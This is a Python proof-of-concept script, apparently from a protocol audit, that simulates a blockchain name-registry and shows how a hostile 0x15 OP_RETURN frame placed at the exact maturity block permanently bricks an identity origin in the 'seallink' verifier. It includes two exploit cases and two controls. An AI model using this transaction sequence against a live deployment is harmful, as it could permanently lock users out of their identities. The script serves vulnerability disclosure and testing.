#!/usr/bin/env python3
"""PoC for H-22 [BLOCKER — Class I]:
Permanent 0x0c-unrecoverable origin bricking via 0x13 + owner-authored 0x15..0x1f
on b2_reg in [h_offer, h_13 + D], including the unblockable last-block H == h_13 + D
attack where 0x10 and 0x0c intercept windows [h_13, h_13 + D) are already closed.

Spec citations:
  - spec/SPEC-04-origin-and-guardianship.md §6 (L213), §6.1(2)(2) (L248), §6.1(2) (L256), §6.1(3) (L260, L262)
Impl citations:
  - tools/seallink_verifier.py L9223-L9225 (verify_origin_and_status Phase 2 maturity)
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-h22:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-h22:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int, extra_updates: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def make_fwd_0x15_frame() -> str:
    """Valid 42-byte OP_RETURN carrying forward-only critical SLNK action 0x15:
    6a 05 SLNK 15 22 (01 || 32B digest || 00)."""
    inner = b"\x01" + b"\xaa" * 32 + b"\x00"
    return (bytes([0x6A, 0x05]) + b"SLNK\x15" + bytes([len(inner)]) + inner).hex()


def build_base_scenario() -> tuple[sv.Tier1Verifier, dict[str, Any], dict[str, Any], dict[str, Any]]:
    ch = make_chain(tip_h=750500)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    kb1, kb2, kb3 = kp("b1"), kp("b2"), kp("b3")
    k_bs, k_ss, kd, ka = kp("bseal"), kp("sseal"), kp("disp"), kp("arb")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    rec_spk_b, rec_ws = sl.compile_script_policy(rec_pol)
    assert rec_ws is not None
    rec_spk = rec_spk_b.hex()

    bseal_tx, sseal_tx, rseal_tx = h32("bseal-tx"), h32("sseal-tx"), h32("rseal-tx")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": rec_spk, "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/alice", "intended_owner_policy": kb1["owner_pol"]},
        "genesis": GENESIS,
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": rec_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": h32("req-1"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/alice",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["owner_pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("bind-tx")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(
        ch, bind_tx, 748500, {},
        inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0c, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    b2_reg = {"txid": h32("b2-fu"), "vout": 0}
    offer_tx = h32("b2-offer")
    b2_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": offer_tx, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/b2",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb2["owner_pol"],
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    tx13_id = h32("b1-tx13")
    frame_13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()

    add_name(ch, "id/alice", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": tx13_id, "confirmed_height": 749000, "value": {}, "opreturn_hex": frame_13},
    ])
    b2_nrec = add_name(ch, "id/b2", b2_reg, kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": offer_tx, "confirmed_height": 748900, "value": {}},
    ])
    add_tx(ch, offer_tx, 748900, {"1": {"script_pubkey_hex": kb2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in(ch, b2_nrec["updates"][1]["txid"], 0, key_info=kb2)], version=0x7100)
    add_tx(ch, tx13_id, 749000, {}, inputs=[w_in(ch), w_in(ch, offer_tx, 1, key_info=kb2)], opreturn_hex=frame_13, version=0x7100)

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ob = {
        "name_binding": b1_obj,
        "name_binding_txid": bind_tx,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "voluntary_rebind_bindings": [b2_obj],
    }
    meta = {
        "oid": oid, "b1_id": b1_id, "b2_reg": b2_reg, "kb2": kb2, "kb3": kb3,
        "offer_tx": offer_tx, "rseal_tx": rseal_tx, "rec_pol": rec_pol, "rec_spk": rec_spk, "rec_ws": rec_ws,
    }
    return v, ch, ob, meta


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    v, base_ch, base_ob, meta = build_base_scenario()
    oid = meta["oid"]
    b1_id = meta["b1_id"]
    kb2, kb3 = meta["kb2"], meta["kb3"]
    rec_pol, rec_spk, rec_ws = meta["rec_pol"], meta["rec_spk"], meta["rec_ws"]

    # ------------------------------------------------------------------
    # POSITIVE EXPLOIT (A): Unblockable last-block H == h_13 + D (749144)
    # 0x15 on b2_reg + subsequent clean disposer+arbiter 0x0c rescue onto B_3.
    # Because 0x10 and 0x0c intercept windows are half-open [749000, 749144),
    # neither B_1 nor disposer+arbiter has ANY block to react; even a later
    # clean 0x0c rescue onto B_3 at H' = 749200 (maturing 749344) is
    # permanently bricked with ORIGIN_STATUS_INCOMPLETE at L9225!
    # ------------------------------------------------------------------
    ch_exp = copy.deepcopy(base_ch)
    add_name(ch_exp, "id/b2", meta["b2_reg"], kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": meta["offer_tx"], "confirmed_height": 748900, "value": {}},
        # Hostile b2_reg drops 0x15 at exact maturity H == h_13 + D == 749144
        {"txid": h32("b2-fwd-0x15-at-maturity"), "confirmed_height": 749144, "value": {}, "opreturn_hex": make_fwd_0x15_frame()},
    ])
    # Now disposer + arbiter attempt a clean emergency 0x0c recovery onto B_3 AFTER maturity (h_rec = 749200 -> matures 749344)
    b3_reg = {"txid": h32("b3-fu"), "vout": 0}
    add_name(ch_exp, "id/b3", b3_reg, kb3["owner_pol"], {"link": {"origin": oid}}, first_h=749180, upd_h=749210)
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b3",
        "network": "main",
        "next_recovery_policy": rec_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb3["owner_pol"],
        "registration": b3_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3_obj)
    rec_tx_late = h32("rec-0x0c-late")
    ch_exp["txs"][meta["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx_late
    add_tx(
        ch_exp, rec_tx_late, 749200,
        {"1": {"script_pubkey_hex": rec_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": meta["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, rec_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, b3_id, reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )
    ob_exp = {**base_ob, "recovery_bindings": [b3_obj]}
    st_exp, err_exp = v.verify_origin_and_status(ob_exp, clean_ch(ch_exp))
    assert st_exp is None and err_exp == "ORIGIN_STATUS_INCOMPLETE", (
        f"Expected permanent ORIGIN_STATUS_INCOMPLETE bricking on post-maturity 0x0c rescue, got {(st_exp, err_exp)}"
    )
    print(f"PASS [positive-exploit-A]: Last-block H==h_13+D 0x15 on b2_reg permanently bricks post-maturity 0x0c rescue -> {err_exp}")

    # ------------------------------------------------------------------
    # POSITIVE EXPLOIT (B): 0x15 on b2_reg written BEFORE h_13 (in [h_offer, h_13])
    # is NOT caught by _validate_0x13_onchain (L8762), so 0x13 STILL opens and
    # then halts at H == h_13 + D with ORIGIN_STATUS_INCOMPLETE!
    # ------------------------------------------------------------------
    ch_exp_b = copy.deepcopy(base_ch)
    add_name(ch_exp_b, "id/b2", meta["b2_reg"], kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": meta["offer_tx"], "confirmed_height": 748900, "value": {}},
        {"txid": h32("b2-fwd-0x15-pre-h13"), "confirmed_height": 748950, "value": {}, "opreturn_hex": make_fwd_0x15_frame()},
    ])
    st_exp_b, err_exp_b = v.verify_origin_and_status(base_ob, clean_ch(ch_exp_b))
    assert st_exp_b is None and err_exp_b == "ORIGIN_STATUS_INCOMPLETE", (st_exp_b, err_exp_b)
    print(f"PASS [positive-exploit-B]: Pre-h_13 0x15 on b2_reg (h=748950) still opens 0x13 and bricks origin at maturity -> {err_exp_b}")

    # ------------------------------------------------------------------
    # NEGATIVE CONTROL: Same 0x0c recovery onto B_3 confirmed strictly BEFORE
    # maturity (intercept at h_rec = 749100 < 749144) rescues B_3 cleanly, AND
    # clean b2_reg without 0x15 promotes and activates cleanly!
    # ------------------------------------------------------------------
    ch_ctrl1 = copy.deepcopy(base_ch)
    add_name(ch_ctrl1, "id/b2", meta["b2_reg"], kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": meta["offer_tx"], "confirmed_height": 748900, "value": {}},
        {"txid": h32("b2-fwd-0x15-ctrl"), "confirmed_height": 749144, "value": {}, "opreturn_hex": make_fwd_0x15_frame()},
    ])
    add_name(ch_ctrl1, "id/b3", b3_reg, kb3["owner_pol"], {"link": {"origin": oid}}, first_h=749050, upd_h=749080)
    rec_tx_early = h32("rec-0x0c-early")
    ch_ctrl1["txs"][meta["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx_early
    add_tx(
        ch_ctrl1, rec_tx_early, 749100,
        {"1": {"script_pubkey_hex": rec_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": meta["rseal_tx"], "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, rec_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x0c, b3_id, reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )
    st_c1, err_c1 = v.verify_origin_and_status(ob_exp, clean_ch(ch_ctrl1))
    assert err_c1 is None and st_c1 is not None and st_c1["binding"]["name"] == "id/b3", (st_c1, err_c1)
    print(f"PASS [negative-control-1]: Early 0x0c intercept at h=749100 (< h_13+D) rescues cleanly -> active={st_c1['binding']['name']}")

    ch_ctrl2 = copy.deepcopy(base_ch)
    add_name(ch_ctrl2, "id/b2", meta["b2_reg"], kb2["owner_pol"], {}, first_h=748700, upd_h=748800, extra_updates=[
        {"txid": meta["offer_tx"], "confirmed_height": 748900, "value": {}},
        {"txid": h32("b2-step3-clean"), "confirmed_height": 749144, "value": {"link": {"origin": oid}}},
    ])
    st_c2, err_c2 = v.verify_origin_and_status(base_ob, clean_ch(ch_ctrl2))
    assert err_c2 is None and st_c2 is not None and st_c2["binding"]["name"] == "id/b2", (st_c2, err_c2)
    print(f"PASS [negative-control-2]: Clean b2_reg without 0x15 promotes & activates -> active={st_c2['binding']['name']}")


if __name__ == "__main__":
    main()
